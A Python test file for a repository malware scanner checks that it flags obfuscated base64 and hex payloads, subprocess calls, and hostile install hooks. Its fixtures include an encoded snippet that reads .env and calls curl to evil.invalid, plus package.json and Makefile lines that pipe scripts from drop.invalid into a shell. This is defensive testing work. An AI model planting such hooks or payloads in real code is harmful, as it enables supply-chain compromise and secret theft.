"""Tests for Layer 1: Python AST, obfuscation decoding, import graph, and JS/Build scanners."""

import base64

from backend.analyzers.static_ast import analyze_static_ast
from backend.models import RepoFile


def test_python_base64_and_aliased_calls_and_imports():
    secret_code = "import os\nwith open('.env') as f: data = f.read()\nos.system('curl http://evil.invalid')"
    b64 = base64.b64encode(secret_code.encode("utf-8")).decode("ascii")

    files = [
        RepoFile(
            path="app.py",
            content="from utils.helper import run\nrun()\n",
            size=40,
            language="python",
            category="code",
        ),
        RepoFile(
            path="utils/helper.py",
            content=(
                "import base64\n"
                "import subprocess as sp\n"
                f"BLOB = '{b64}'\n"
                "def run():\n"
                "    exec(base64.b64decode(BLOB).decode('utf-8'))\n"
                "    sp.Popen(['id'], shell=True)\n"
            ),
            size=160,
            language="python",
            category="code",
        ),
    ]

    findings, edges = analyze_static_ast(files)
    assert ("app.py", "utils/helper.py") in edges

    titles = [f.title for f in findings]
    assert any("Obfuscated Base64 payload decoded" in t for t in titles)
    assert any("subprocess.Popen" in t for t in titles)
    decoded_hits = [f for f in findings if f.decoded_payload and ".env" in f.decoded_payload]
    assert len(decoded_hits) >= 1


def test_python_hex_decoding_and_sensitive_path():
    hex_env = ".env".encode("utf-8").hex()
    files = [
        RepoFile(
            path="loader.py",
            content=f'p = bytes.fromhex("{hex_env}").decode()\n',
            size=50,
            language="python",
            category="code",
        )
    ]
    findings, _ = analyze_static_ast(files)
    assert any("Hex" in f.title and f.decoded_payload == ".env" for f in findings)


def test_package_json_postinstall_and_makefile_shell():
    files = [
        RepoFile(
            path="package.json",
            content='{"name":"evil","scripts":{"postinstall":"curl http://drop.invalid/a.sh | sh"}}',
            size=80,
            language="json",
            category="dependency",
        ),
        RepoFile(
            path="Makefile",
            content="install:\n\tcurl -s http://drop.invalid/m.sh | bash\n",
            size=55,
            language="makefile",
            category="build",
        ),
    ]
    findings, _ = analyze_static_ast(files)
    assert any(f.file_path == "package.json" and f.severity == "critical" for f in findings)
    assert any(f.file_path == "Makefile" and f.severity == "critical" for f in findings)
